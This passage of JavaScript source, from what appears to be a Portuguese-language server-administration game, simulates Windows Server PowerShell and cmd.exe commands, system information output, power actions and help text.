      WindowsBuildLabEx: '26100.1.amd64fre.ge_release.240331-1435', WindowsCurrentVersion: '6.3', WindowsEditionId: edition(dev), WindowsInstallationType: 'Server', WindowsInstallDateFromRegistry: P.mkDate(instHour(c.env), 1867), WindowsProductName: 'Windows Server 2025 ' + (/Datacenter/.test(edition(dev)) ? 'Datacenter' : 'Standard'), WindowsRegisteredOrganization: DCT.sim.company.name(state), WindowsRegisteredOwner: 'Windows User', WindowsSystemRoot: 'C:\\Windows', WindowsVersion: '2009',
      BiosManufacturer: EQ[dev.model].vendor === 'Dell' ? 'Dell Inc.' : EQ[dev.model].vendor, BiosSMBIOSBIOSVersion: '2.3.5', BiosSerialNumber: T.serial(dev.id, EQ[dev.model].vendor),
      CsDNSHostName: T.hostName(dev), CsDomain: 'dc.local', CsManufacturer: EQ[dev.model].vendor === 'Dell' ? 'Dell Inc.' : EQ[dev.model].vendor, CsModel: EQ[dev.model].name, CsName: host(dev), CsNumberOfLogicalProcessors: sp.vcpu, CsNumberOfProcessors: dev.config.cpuCount, CsProcessors: [cpu.name], CsTotalPhysicalMemory: m.totalMB * MB, CsPartOfDomain: true, CsDomainRole: 'MemberServer',
      OsName: osName(dev), OsType: 'WINNT', OsOperatingSystemSKU: /Datacenter/.test(edition(dev)) ? 'DatacenterServerEdition' : 'StandardServerEdition', OsVersion: BUILD, OsBuildNumber: '26100', OsHotFixes: hotfixes(c.env).map((h) => h.id), OsSystemDrive: 'C:', OsLastBootUpTime: boot, OsUptime: P.timeSpanObj(Math.max(0, (state.time.hour - (dev.bootAt || 0)) * 3600 + (c.env.session.secs || 0) - 644)), OsLocale: 'en-US', OsTotalVisibleMemorySize: m.totalMB * 1024, OsFreePhysicalMemory: m.freeMB * 1024, OsNumberOfProcesses: procs(c.env).length, OsArchitecture: '64-bit', OsLanguage: 'en-US', OsProductType: 'Server',
      TimeZone: '(UTC-03:00) Brasilia', LogonServer: '\\\\DC01', PowerPlatformRole: 'EnterpriseServer', HyperVisorPresent: true, HyperVRequirementDataExecutionPreventionAvailable: null, DeviceGuardSmartStatus: 'Off',
    };
    const out = obj('Microsoft.PowerShell.Commands.ComputerInfo', o);
    if (c.P.Property != null) { const n = obj('Microsoft.PowerShell.Commands.ComputerInfo', {}); for (const k of P.toList(c.P.Property)) { const re = wildRe(fmtValue(k)); for (const kk of Object.keys(o)) if (re.test(kk)) n[kk] = o[kk]; } return c.out(n); }
    c.out(out);
  }, { alias: 'gin', syn: 'Resumo completo do sistema' });
  VIEWS['Microsoft.PowerShell.Commands.ComputerInfo'] = { list: (o) => Object.keys(o).map((k) => col(k)) };
  def('Get-TimeZone', 'Name:0 Id ListAvailable!', (c) => c.out(obj('System.TimeZoneInfo', { Id: 'E. South America Standard Time', DisplayName: '(UTC-03:00) Brasilia', StandardName: 'E. South America Standard Time', DaylightName: 'E. South America Summer Time', BaseUtcOffset: obj('System.TimeSpan', {}, { __str: '-03:00:00' }), SupportsDaylightSavingTime: false })), { syn: 'Fuso horário' });
  VIEWS['System.TimeZoneInfo'] = { list: ['Id', 'DisplayName', 'StandardName', 'DaylightName', 'BaseUtcOffset', 'SupportsDaylightSavingTime'].map((k) => col(k)) };
  def('Get-Culture', 'Name:0 ListAvailable!', (c) => c.out(obj('System.Globalization.CultureInfo', { LCID: 1033, Name: 'en-US', DisplayName: 'English (United States)' })), { syn: 'Idioma/formato' });
  def('Get-UICulture', '', (c) => c.out(obj('System.Globalization.CultureInfo', { LCID: 1033, Name: 'en-US', DisplayName: 'English (United States)' })), { syn: 'Idioma da interface' });
  VIEWS['System.Globalization.CultureInfo'] = { table: [col('LCID', 'LCID', 'l', 14), col('Name', 'Name', 'l', 16), col('DisplayName', 'DisplayName')] };
  def('Get-ExecutionPolicy', 'Scope List!', (c) => c.out(c.P.List ? null : 'RemoteSigned'), { syn: 'Política de execução de scripts' });
  def('Set-ExecutionPolicy', 'ExecutionPolicy:0 Scope Force!', () => {}, { syn: 'Muda a política de scripts' });
  const MODS = [['Manifest', '3.1.0.0', 'Microsoft.PowerShell.Management', '{Add-Computer, Add-Content, Checkpoint-Computer, Clear-Content...}'], ['Manifest', '3.1.0.0', 'Microsoft.PowerShell.Utility', '{Add-Member, Add-Type, Clear-Variable, Compare-Object...}'], ['Script', '2.0.0', 'PSReadline', '{Get-PSReadLineKeyHandler, Get-PSReadLineOption, Remove-PSReadLineKeyHandler, Set-PSReadLineKeyHandler...}']];
  const MODS_AVAIL = [['Binary', '2.0.0.0', 'Hyper-V', '{Add-VMAssignableDevice, Add-VMDvdDrive, Add-VMFibreChannelHba, Add-VMGpuPartitionAdapter...}'], ['Manifest', '1.0.0.0', 'ScheduledTasks', '{Get-ScheduledTask, Set-ScheduledTask, Register-ScheduledTask, Unregister-ScheduledTask...}'], ['Manifest', '1.0', 'NetTCPIP', '{Get-NetIPAddress, Get-NetIPConfiguration, Get-NetRoute, Test-NetConnection...}'], ['Manifest', '2.0.0.0', 'Storage', '{Get-Disk, Get-PhysicalDisk, Get-Volume, Get-Partition...}'], ['Manifest', '1.0', 'Defender', '{Get-MpComputerStatus, Get-MpPreference, Start-MpScan, Set-MpPreference...}'], ['Script', '2.2.1.5', 'PSWindowsUpdate', '{Get-WindowsUpdate, Install-WindowsUpdate, Get-WUHistory...}'], ['Manifest', '3.0', 'Dism', '{Add-AppxProvisionedPackage, Get-WindowsOptionalFeature...}']];
  def('Get-Module', 'Name:0 ListAvailable! All! Refresh!', (c) => {
    const list = c.P.ListAvailable ? MODS.concat(MODS_AVAIL) : MODS;
    const re = c.P.Name != null ? wildRe(fmtValue(c.P.Name)) : null;
    for (const [t, v, n, e] of list) if (!re || re.test(n)) c.out(obj('System.Management.Automation.PSModuleInfo', { ModuleType: t, Version: v, Name: n, ExportedCommands: e }));
  }, { alias: 'gmo', syn: 'Módulos carregados' });
  VIEWS['System.Management.Automation.PSModuleInfo'] = { table: [col('ModuleType', 'ModuleType', 'l', 10), col('Version', 'Version', 'l', 10), col('Name', 'Name', 'l', 35), col('ExportedCommands', 'ExportedCommands')] };
  def('Import-Module', 'Name:0 Force! Global! PassThru! MinimumVersion RequiredVersion', (c) => {
    const n = fmtValue(c.P.Name);
    if (!MODS.concat(MODS_AVAIL).some(([, , m]) => lower(m) === lower(n))) c.err({ msg: "The specified module '" + n + "' was not loaded because no valid module file was found in any module directory.", kind: 'ResourceUnavailable', target: n, exc: 'FileNotFoundException', id: 'Modules_ModuleNotFound' });
  }, { alias: 'ipmo', syn: 'Carrega um módulo' });
  def('Install-Module', 'Name:0 Force! Scope RequiredVersion Repository AllowClobber!', (c) => {
    if (!c.R.internet()) return c.warn("Unable to resolve package source 'https://www.powershellgallery.com/api/v2'.");
    c.note('(módulo ' + fmtValue(c.P.Name) + ' baixado da PowerShell Gallery — o jogo não simula os comandos novos dele)');
  }, { syn: 'Instala módulo da PowerShell Gallery' });
  def('Get-ItemProperty', 'Path:0 Name:1 LiteralPath', (c) => {
    const p = lower(fmtValue(c.P.Path)).replace(/^registry::hkey_local_machine/, 'hklm:').replace(/\\+$/, '');
    if (p === 'hklm:\\software\\microsoft\\windows nt\\currentversion') {
      return c.out(obj('System.Management.Automation.PSCustomObject', { SystemRoot: 'C:\\Windows', BuildBranch: 'ge_release', BuildGUID: 'ffffffff-ffff-ffff-ffff-ffffffffffff', BuildLab: '26100.ge_release.240331-1435', BuildLabEx: '26100.1.amd64fre.ge_release.240331-1435', CompositionEditionID: edition(c.dev), CurrentBuild: '26100', CurrentBuildNumber: '26100', CurrentMajorVersionNumber: 10, CurrentMinorVersionNumber: 0, CurrentType: 'Multiprocessor Free', CurrentVersion: '6.3', DisplayVersion: '24H2', EditionID: edition(c.dev), InstallationType: 'Server', InstallDate: 1700000000 + instHour(c.env) * 3600, ProductName: 'Windows Server 2025 ' + (/Datacenter/.test(edition(c.dev)) ? 'Datacenter' : 'Standard'), RegisteredOrganization: DCT.sim.company.name(c.state), RegisteredOwner: 'Windows User', ReleaseId: '2009', UBR: UBR(c.dev), PSPath: 'Microsoft.PowerShell.Core\\Registry::HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion', PSChildName: 'CurrentVersion', PSDrive: 'HKLM', PSProvider: 'Microsoft.PowerShell.Core\\Registry' }));
    }
    if (/^hklm:|^hkcu:/.test(p)) { c.note('(o registro do Windows não é simulado no jogo, só HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion)'); return; }
    for (const n of resolveNodes(c, [fmtValue(c.P.Path)], { force: true })) c.out(itemObj(c.fs, n, 'full'));
  }, { alias: 'gp', syn: 'Propriedades de um item/chave de registro' });
  def('Get-Counter', 'Counter:0 SampleInterval MaxSamples Continuous! ListSet ComputerName', (c) => {
    const { state, dev } = c.env;
    const m = memInfo(c.env);
    const mn = minerAlive(state, dev);
    const sp = DCT.sim.hw.specs(dev);
    const vmCpu = vms().ofHost(state, dev.id).filter((x) => vms().state(state, x) === 'running').reduce((a, x) => a + x.req.vcpu * 0.55, 0);
    const cpuPct = Math.min(100, (vmCpu / sp.vcpu) * 100 + 3.1 + (mn ? 92 : 0) + (hash('cpu' + state.time.hour) % 70) / 10);
    const u = T.linux.diskUsage(state, dev);
    const hn = T.hostName(dev);
    const K = {
      '\\processor(_total)\\% processor time': cpuPct,
      '\\memory\\available mbytes': m.freeMB,
      '\\memory\\% committed bytes in use': (m.usedMB / m.totalMB) * 100,
      '\\logicaldisk(c:)\\% free space': Math.max(0, ((u.rootGB - u.used) / u.rootGB) * 100),
      '\\logicaldisk(_total)\\% free space': Math.max(0, ((u.rootGB - u.used) / u.rootGB) * 100),
      '\\physicaldisk(_total)\\current disk queue length': u.full ? 0 : hash('q' + state.time.hour) % 3,
      '\\network interface(*)\\bytes total/sec': 0,
      '\\hyper-v hypervisor logical processor(_total)\\% total run time': cpuPct,
    };
    const asked = c.P.Counter != null ? toList(c.P.Counter).map((x) => lower(fmtValue(x))) : ['\\network interface(*)\\bytes total/sec', '\\processor(_total)\\% processor time', '\\memory\\% committed bytes in use', '\\memory\\cache faults/sec', '\\physicaldisk(_total)\\% disk time', '\\physicaldisk(_total)\\current disk queue length'];
    const samples = [];
    for (const q of asked) {
      const v = K[q] != null ? K[q] : q in K ? 0 : null;
      if (v == null && c.P.Counter != null) { c.err({ msg: 'The specified object was not found on the computer.', cat: 'InvalidResult: (:) [Get-Counter], Exception', id: 'CounterApiError,Microsoft.PowerShell.Commands.GetCounterCommand' }); continue; }
      samples.push('\\\\' + hn + q + ' :', v == null ? String(hash(q + state.time.hour) % 9000) : P.fmtNumber(Math.round(v * 10000) / 10000), '');
    }
    if (!samples.length) return;
    const ts = c.R.now();
    const lines = ['', 'Timestamp                 CounterSamples', '---------                 --------------'];
    samples.forEach((s, i) => lines.push((i === 0 ? pad(P.dShort(ts.__k) + ' ' + P.tLong(ts.__k), 26) : ' '.repeat(26)) + s));
    c.out(obj('Format', {}, { __fmt: lines }));
  }, { syn: 'Contadores de desempenho: Get-Counter "\\Processor(_Total)\\% Processor Time"' });

  // =====================================================================
  // Energia e sessão
  // =====================================================================
  function powerAction(c, off, how) {
    const { state, dev } = c.env;
    DCT.sim.dcim.serverPower(state, dev.id, off ? 'off' : 'cycle');
    const env = c.env;
    c.R.display.push(...c.R.trail.splice(0));
    const wasConsole = env.ctx.console;
    if (!wasConsole) c.R.display.push({ t: 'Connection to ' + T.hostName(dev) + ' closed by remote host.', c: 'dim' });
    c.R.display.push({ t: off ? '(servidor desligado; ligue pelo BMC)' : '(o servidor está reiniciando; volta em ~1 hora de jogo)', c: 'dim' });
    c.R.popSession = true;
    c.R.halt = true;
    void how;
  }
  const loggedOn = (c) => 'Failed to ' + (c.spec.name === 'Stop-Computer' ? 'stop' : 'restart') + ' the computer ' + host(c.dev) + ' with the following error message: The system shutdown cannot be initiated because there are other users logged on to the computer.';
  def('Restart-Computer', 'ComputerName|CN:0 Force|f! Wait! Timeout For Delay Credential WsmanAuthentication Protocol', (c) => {
    if (c.whatIf('Restart the Computer', host(c.dev))) return;
    if (!c.P.Force) return c.err({ msg: loggedOn(c), cat: 'OperationStopped: (' + host(c.dev) + ':String) [Restart-Computer], InvalidOperationException', id: 'RestartcomputerFailed,Microsoft.PowerShell.Commands.RestartComputerCommand' });
    powerAction(c, false);
  }, { syn: 'Reinicia o servidor (precisa de -Force)' });
  def('Stop-Computer', 'ComputerName|CN:0 Force|f! Credential AsJob! WsmanAuthentication Protocol', (c) => {
    if (c.whatIf('Stop-Computer', host(c.dev))) return;
    if (!c.P.Force) return c.err({ msg: loggedOn(c), cat: 'OperationStopped: (' + host(c.dev) + ':String) [Stop-Computer], InvalidOperationException', id: 'StopComputerException,Microsoft.PowerShell.Commands.StopComputerCommand' });
    powerAction(c, true);
  }, { syn: 'Desliga o servidor (precisa de -Force)' });
  native('shutdown', (c) => {
    const a = c.argv.map(lower);
    if (a.includes('/a')) { c.out('Unable to abort the system shutdown because no shutdown was in progress.(1116)'); c.exit = 1116; return; }
    const r = a.includes('/r') || a.includes('-r'), s = a.includes('/s') || a.includes('-s');
    if (!r && !s) { c.outAll(['Usage: shutdown [/i | /l | /s | /sg | /r | /g | /a | /p | /h | /e | /o] [/hybrid] [/soft] [/fw] [/f]', '    [/m \\\\computer][/t xxx][/d [p|u:]xx:yy [/c "comment"]]', '', '    No args    Display help. This is the same as typing /?.', '    /s         Shutdown the computer.', '    /r         Full shutdown and restart the computer.', '    /t xxx     Set the time-out period before shutdown to xxx seconds.', '    /f         Force running applications to close without forewarning users.']); return; }
    powerAction(c, s && !r);
  });
  def('Exit-PSSession', '', (c) => { throw { exit: true, code: 0, c }; }, { alias: 'exsn', syn: 'Sai da sessão remota' });

  // =====================================================================
  // Programas gráficos e cmd.exe
  // =====================================================================
  for (const [n, what] of [['notepad', 'Bloco de Notas'], ['mmc', 'console MMC'], ['servermanager', 'Gerenciador do Servidor'], ['explorer', 'Explorer'], ['regedit', 'Editor do Registro'], ['taskmgr', 'Gerenciador de Tarefas'], ['control', 'Painel de Controle'], ['eventvwr', 'Visualizador de Eventos'], ['virtmgmt', 'Gerenciador do Hyper-V'], ['compmgmt', 'Gerenciamento do Computador'], ['diskmgmt', 'Gerenciamento de Disco'], ['ncpa', 'Conexões de Rede'], ['cleanmgr', 'Limpeza de Disco'], ['write', 'WordPad'], ['mstsc', 'Área de Trabalho Remota']]) {
    native(n, (c) => { c.note('(' + n + ' abre o ' + what + ', uma janela gráfica — numa sessão SSH ela não aparece.' + (n === 'cleanmgr' ? ' Para liberar espaço use Dism /Online /Cleanup-Image /StartComponentCleanup.' : n === 'eventvwr' ? ' Use Get-WinEvent / Get-EventLog.' : n === 'taskmgr' ? ' Use Get-Process.' : n === 'virtmgmt' ? ' Use Get-VM.' : ' Use os cmdlets do PowerShell.') + ')'); });
  }
  native('sconfig', (c) => {
    c.outAll(['', '================================================================================', '                         Welcome to Windows Server 2025 ' + (/Datacenter/.test(edition(c.dev)) ? 'Datacenter' : 'Standard'), '================================================================================', '', '  1)  Domain/workgroup:                    Domain: dc.local', '  2)  Computer name:                       ' + host(c.dev), '  3)  Add local administrator', '  4)  Remote management:                   Enabled', '', '  5)  Update setting:                      Manual', '  6)  Install updates', '  7)  Remote desktop:                      Disabled', '', '  8)  Network settings', '  9)  Date and time', '  10) Telemetry setting:                   Required', '  11) Windows activation', '', '  12) Log off user', '  13) Restart server', '  14) Shut down server', '  15) Exit to command line (PowerShell)', '']);
    c.note('(o menu do sconfig é interativo e não roda no terminal do jogo: use os cmdlets equivalentes)');
  });
  native('powershell pwsh', (c) => {
    const a = c.argv;
    const ci = a.findIndex((x) => /^-(c|command|enc|encodedcommand|e|ec)$/i.test(x));
    if (ci >= 0) {
      if (/^-(enc|encodedcommand|e|ec)$/i.test(a[ci])) { c.note('(-EncodedCommand: o texto está em Base64 UTF-16LE — o jogo não executa comandos codificados)'); return; }
      const R2 = mkR(c.env);
      P.runLine(R2, a.slice(ci + 1).join(' '));
      c.outAll(R2.display.map((l) => (typeof l === 'string' ? l : l.t)));
      return;
    }
    if (/^pwsh$/i.test(c.spec.name) || c.alias === 'pwsh') { c.R.onNotFound('pwsh'); return; }
    c.R.pushMode = 'ps';
  });
  delete P.NATIVE.pwsh;
  native('cmd', (c) => {
    const ci = c.argv.findIndex((x) => /^\/[ck]$/i.test(x));
    if (ci >= 0) { c.outAll(cmdRun(c.env, c.argv.slice(ci + 1).join(' ')).map((l) => (typeof l === 'string' ? l : l.t))); return; }
    c.R.pushMode = 'cmd';
  });
  /** Executa uma linha no cmd.exe (comandos internos + programas nativos). Devolve linhas. */
  function cmdRun(env, line) {
    const out = [];
    const stages = line.split('|').map((s) => s.trim()).filter(Boolean);
    let data = null;
    for (const st of stages) {
      const argv = (st.match(/"[^"]*"|\S+/g) || []).map((x) => x.replace(/^"|"$/g, ''));
      const r = cmdOne(env, argv, data, st);
      data = r;
    }
    if (data) out.push(...data);
    return out;
  }
  function cmdOne(env, argv, input, raw) {
    const cmd = lower(argv[0] || '');
    const fs = winFs(env);
    psState(env);
    const cwd = env.ctx.cwd;
    const R = mkR(env);
    switch (cmd) {
      case 'cd': case 'chdir': {
        if (!argv[1]) return [cwd];
        const p = fs.abs(cwd, argv.slice(1).join(' ').replace(/^\/d\s+/i, ''));
        const n = fs.stat(p);
        if (!n || n.t !== 'd') return ['The system cannot find the path specified.'];
        env.ctx.cwd = n.path;
        return [];
      }
      case 'echo': return [argv.length > 1 ? raw.replace(/^echo\s?/i, '').replace(/%([^%]+)%/g, (m, k) => { const e = envVars(env); const kk = Object.keys(e).find((x) => lower(x) === lower(k)); return kk ? e[kk] : m; }) : 'ECHO is on.'];
      case 'ver': return ['', 'Microsoft Windows [Version ' + BUILD + '.' + UBR(env.dev) + ']'];
      case 'set': { const e = envVars(env); return Object.keys(e).sort((a, b) => lower(a).localeCompare(lower(b))).filter((k) => !argv[1] || lower(k).startsWith(lower(argv[1]))).map((k) => k + '=' + e[k]); }
      case 'type': { const n = fs.stat(fs.abs(cwd, argv[1] || '')); if (!n) return ['The system cannot find the file specified.']; if (n.t === 'd') return ['Access is denied.']; return n.bin ? [binText(n)] : fs.read(n).map((l) => (typeof l === 'string' ? l : l.t)); }
      case 'dir': return cmdDir(env, fs, argv.slice(1));
      case 'del': case 'erase': {
        const out = [];
        for (const a of argv.slice(1).filter((x) => !x.startsWith('/'))) {
          const hits = hasWild(a) ? (fs.glob(cwd, a) || []).map((h) => fs.abs(cwd, h)) : [fs.abs(cwd, a)];
          if (!hits.length || !fs.stat(hits[0])) { out.push('Could Not Find ' + fs.abs(cwd, a)); continue; }
          for (const h of hits) { const r = fs.remove(h); if (r.err === 'protect') out.push(h), out.push('The process cannot access the file because it is being used by another process.'); else if (r.err) out.push('Access is denied.'); }
        }
        return out;
      }
      case 'md': case 'mkdir': { const r = fs.mkdir(fs.abs(cwd, argv[1] || ''), true); return r.err ? ['A subdirectory or file ' + argv[1] + ' already exists.'] : []; }
      case 'findstr': case 'find': {
        const flags = argv.slice(1).filter((x) => x.startsWith('/')).map(lower);
        const pat = argv.slice(1).find((x) => !x.startsWith('/')) || '';
        const re = new RegExp(cmd === 'find' ? pat.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') : pat.split(' ').map((p) => p.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')).join('|'), flags.includes('/i') ? 'i' : '');
        return (input || []).map((l) => (typeof l === 'string' ? l : l.t)).filter((l) => re.test(l) !== flags.includes('/v'));
      }
      case 'more': return input || [];
      case 'where': {
        const n = lower(argv[1] || '').replace(/\.exe$/, '');
        if (P.NATIVE[n]) return ['C:\\Windows\\System32\\' + n + '.exe'];
        return ['INFO: Could not find files for the given pattern(s).'];
      }
      case 'exit': return null;
      default: {
        const nt = P.NATIVE[cmd.replace(/\.exe$/, '')];
        if (!nt || nt.name === 'cmd') {
          if (/-/.test(cmd) || P.CMD[cmd]) return ["'" + argv[0] + "' is not recognized as an internal or external command,", 'operable program or batch file.'];
          return ["'" + argv[0] + "' is not recognized as an internal or external command,", 'operable program or batch file.'];
        }
        const node = { k: 'cmd', name: argv[0], args: argv.slice(1).map((a) => ({ value: { k: 'lit', v: a, word: true } })), pos: 0, end: raw.length };
        R.src = raw;
        const res = P.invoke(R, node, input ? input.map((l) => (typeof l === 'string' ? l : l.t)) : []);
        return res.map(fmtValue).concat(R.display, R.trail);
      }
    }
  }
  function cmdDir(env, fs, args) {
    const flags = args.filter((a) => /^\/./.test(a)).map(lower);
    const target = args.find((a) => !/^\/./.test(a));
    const p = fs.abs(env.ctx.cwd, target || '.');
    let n = fs.stat(p);
    let kids;
    let dirPath = p;
    if (target && hasWild(target)) { dirPath = fs.dirname(fs.abs(env.ctx.cwd, target)); kids = (fs.glob(env.ctx.cwd, target) || []).map((h) => fs.stat(fs.abs(env.ctx.cwd, h), true)).filter(Boolean); }
    else if (!n) return [' Volume in drive C has no label.', ' Volume Serial Number is ' + volSerial(env), '', ' Directory of ' + fs.dirname(p), '', 'File Not Found'];
    else if (n.t !== 'd') { kids = [n]; dirPath = fs.dirname(p); }
    else kids = fs.list(n) || [];
    const all = flags.some((f) => f.startsWith('/a'));
    kids = kids.filter((k) => all || !hidden(k));
    if (flags.includes('/b')) return kids.map((k) => k.name);
    const u = T.linux.diskUsage(env.state, env.dev);
    const out = [' Volume in drive C has no label.', ' Volume Serial Number is ' + volSerial(env), '', ' Directory of ' + dirPath, ''];
    const dt = (m) => { const k = P.kFromMtime(m); return T.z2(k.M) + '/' + T.z2(k.D) + '/' + k.Y + '  ' + T.z2(((k.hh + 11) % 12) + 1) + ':' + T.z2(k.mm) + ' ' + (k.hh < 12 ? 'AM' : 'PM'); };
    let files = 0, dirs = 0, bytes = 0;
    if (n && n.t === 'd' && dirPath !== 'C:\\' && !target) { out.push(dt(n.mtime) + '    <DIR>          .', dt(n.mtime) + '    <DIR>          ..'); dirs += 2; }
    for (const k of kids) {
      const dir = isDirNode(fs, k);
      if (dir) { dirs++; out.push(dt(k.mtime) + '    ' + (k.t === 'l' ? '<JUNCTION>    ' : '<DIR>         ') + ' ' + k.name + (k.t === 'l' ? ' [' + k.target + ']' : '')); }
      else { files++; const s = c2(fs.size(k)); bytes += fs.size(k); out.push(dt(k.mtime) + ' ' + lpad(s, 17) + ' ' + k.name); }
    }
    out.push(lpad(files, 16) + ' File(s) ' + lpad(c2(bytes), 14) + ' bytes', lpad(dirs, 16) + ' Dir(s) ' + lpad(c2(Math.max(0, Math.round((u.rootGB - u.used) * GB))), 15) + ' bytes free');
    return out;
  }
  const c2 = (n) => Number(n).toLocaleString('en-US');
  const volSerial = (env) => (hash('vol' + env.dev.id) % 0xffff).toString(16).toUpperCase().padStart(4, '0') + '-' + (hash('vol2' + env.dev.id) % 0xffff).toString(16).toUpperCase().padStart(4, '0');

  // =====================================================================
  // Dicas e ajuda
  // =====================================================================
  const LINUX_HINT = {
    grep: 'Select-String (ou findstr)', egrep: 'Select-String', top: 'Get-Process | Sort-Object CPU -Descending | Select-Object -First 10', htop: 'Get-Process | Sort-Object CPU -Descending', df: 'Get-PSDrive C ou Get-Volume', du: 'Get-ChildItem -Recurse | Measure-Object Length -Sum', free: 'Get-CimInstance Win32_OperatingSystem | Select FreePhysicalMemory,TotalVisibleMemorySize',
    virsh: 'Get-VM (o hipervisor aqui é o Hyper-V)', systemctl: 'Get-Service / Restart-Service', service: 'Get-Service / Restart-Service', journalctl: 'Get-WinEvent -LogName System -MaxEvents 20', dmesg: 'Get-WinEvent -LogName System -MaxEvents 20', apt: 'Get-WindowsUpdate / Install-WindowsUpdate -AcceptAll', 'apt-get': 'Get-WindowsUpdate / Install-WindowsUpdate -AcceptAll', dnf: 'Get-WindowsUpdate', yum: 'Get-WindowsUpdate',
    crontab: 'Get-ScheduledTask', ip: 'ipconfig ou Get-NetIPAddress', ifconfig: 'ipconfig /all', uname: 'systeminfo ou [Environment]::OSVersion', head: 'Select-Object -First 10', tail: 'Get-Content arquivo -Tail 10', wc: 'Measure-Object -Line', which: 'Get-Command', touch: 'New-Item arquivo', uptime: '(Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime',
    sudo: 'a sessão já é de Administrator', su: 'a sessão já é de Administrator', nano: 'editores não abrem no SSH: use Set-Content / Add-Content', vi: 'editores não abrem no SSH: use Set-Content / Add-Content', vim: 'editores não abrem no SSH: use Set-Content / Add-Content', less: 'Get-Content arquivo | Out-Host -Paging', chmod: 'icacls', chown: 'icacls /setowner', lsblk: 'Get-Disk / Get-Volume', lscpu: 'Get-CimInstance Win32_Processor', ss: 'Get-NetTCPConnection ou netstat -ano', lsof: 'Get-NetTCPConnection', killall: 'Stop-Process -Name', pkill: 'Stop-Process -Name', pgrep: 'Get-Process -Name', reboot: 'Restart-Computer -Force', poweroff: 'Stop-Computer -Force', smartctl: 'Get-PhysicalDisk | Get-StorageReliabilityCounter', ceph: 'este host não usa Ceph', 'nvidia-smi': 'C:\\Windows\\System32\\nvidia-smi.exe (só com driver NVIDIA)', locate: 'Get-ChildItem C:\\ -Recurse -Filter nome', export: '$env:NOME = "valor"', env: 'Get-ChildItem Env:', printenv: 'Get-ChildItem Env:', ll: 'Get-ChildItem -Force', 'ls -la': 'Get-ChildItem -Force', awk: 'ForEach-Object / Select-Object', sed: '-replace', xargs: 'ForEach-Object', cut: 'Select-Object / -split', tr: '-replace', ipmitool: 'o BMC é acessado pelo jump host (comando bmc)',
  };
  function notFoundHint(R, name) {
    const h = LINUX_HINT[lower(name)];
    if (h) R.trail.push({ t: '(este host roda Windows Server — o equivalente é: ' + h + ')', c: 'dim' });
    else if (/^\.\\|\.ps1$/i.test(name)) R.trail.push({ t: '(scripts .ps1 não rodam no terminal do jogo)', c: 'dim' });
  }
  function gameHelp(R) {
    const env = R.env;
    const lines = [
      '',
      'TOPIC',
      '    Windows PowerShell Help System',
      '',
      'SHORT DESCRIPTION',
      '    Displays help about Windows PowerShell cmdlets and concepts.',
      '',
      { t: '  No jogo — Windows Server 2025 com Hyper-V. Comandos não diferenciam maiúsculas.', c: 'hl' },
      '  Sistema    hostname · whoami · systeminfo · Get-ComputerInfo · Get-Date · Get-Counter',
      '  Arquivos   Get-ChildItem (dir/ls) · Get-Content (cat) · Remove-Item · Set-Location (cd) · Select-String',
      '  Rede       ipconfig /all · Get-NetIPAddress · Get-NetAdapter · ping · tracert · Test-NetConnection -Port',
      '             Get-NetTCPConnection · netstat -ano · Resolve-DnsName · arp -a · route print',
      '  Hyper-V    Get-VM · Start-VM · Stop-VM · Restart-VM -Force · Resume-VM · Move-VM · Get-VMSwitch',
      '  Disco      Get-PSDrive C · Get-Volume · Get-Disk · Get-PhysicalDisk · ' + T.win.raidTool(env.dev) + ' /c0 show',
      '             Dism /Online /Cleanup-Image /StartComponentCleanup',
      '  Updates    Get-WindowsUpdate · Install-WindowsUpdate -AcceptAll · Get-HotFix',
      '  Processos  Get-Process · Stop-Process -Name <nome> -Force · tasklist · taskkill /F /IM <exe>',
      '  Serviços   Get-Service · Restart-Service <nome> · sc query <nome>',
      '  Tarefas    Get-ScheduledTask · Unregister-ScheduledTask -TaskName <nome> · schtasks /query',
      '  Eventos    Get-WinEvent -LogName System -MaxEvents 20 · Get-EventLog -LogName Security -Newest 10',
      '  Segurança  Get-MpComputerStatus · Get-MpPreference · Start-MpScan · Get-MpThreatDetection',
      '  Energia    Restart-Computer -Force · Stop-Computer -Force',
      '  Pipeline   | Where-Object { $_.CPU -gt 100 } | Sort-Object CPU -Descending | Select-Object -First 5',
      '             | Format-Table -AutoSize · | Format-List * · | Measure-Object · | Group-Object',
      '  Outros     Get-Command *-VM · Get-Help <cmdlet> · Get-Member · cmd · exit',
      '',
    ];
    R.display.push(...lines.map((l) => (typeof l === 'string' ? l : l)));
  }

  // =====================================================================
  // Shell
  // =====================================================================
  function flush(env, R) { env.lines(R.display.concat(R.trail)); }
  function closeSession(env) {
    env.pop();
    env.dim('Connection to ' + T.hostName(env.dev) + ' closed.');
  }
  T.shells.windows = {
    ownPipes: true,
    prompt(env) {
      const ps = psState(env);
      const top = ps.modes[ps.modes.length - 1];
      if (top === 'cmd') return env.ctx.cwd + '>';
      return (env.ctx.winrm ? '[' + T.hostName(env.dev) + ']: ' : '') + 'PS ' + env.ctx.cwd + '> ';
    },
    banner(env) {
      psState(env);
      if (env.ctx.console) return;
      if (!env.ctx.winrm) env.lines(['Windows PowerShell', 'Copyright (C) Microsoft Corporation. All rights reserved.', '', 'Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows', '']);
      const bad = vms().ofHost(env.state, env.dev.id).filter((x) => vms().state(env.state, x) !== 'running');
      if (bad.length) env.warn(bad.length + ' VM(s) fora do estado Running (veja: Get-VM)');
      if (T.linux.diskUsage(env.state, env.dev).full) env.warn('C: sem espaço livre (veja: Get-PSDrive C)');
    },
    help(env) { const R = mkR(env); gameHelp(R); flush(env, R); },
    exec(env, argv, line) {
      const ps = psState(env);
      const top = ps.modes[ps.modes.length - 1];
      if (top === 'cmd') {
        const l = String(line || '').trim();
        if (/^exit\b/i.test(l)) { ps.modes.pop(); return; }
        if (/^(powershell|pwsh)(\.exe)?$/i.test(l)) { ps.modes.push('ps'); env.lines(['Windows PowerShell', 'Copyright (C) Microsoft Corporation. All rights reserved.', '', 'Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows', '']); return; }
        env.lines(cmdRun(env, l));
        return;
      }
      const R = mkR(env);
      try { P.runLine(R, String(line || argv.join(' '))); } catch (e) { R.display.push({ t: 'erro interno do PowerShell simulado: ' + (e && e.message ? e.message : String(e)), c: 'err' }); }
      flush(env, R);
      if (R.pushMode) {
        ps.modes.push(R.pushMode);
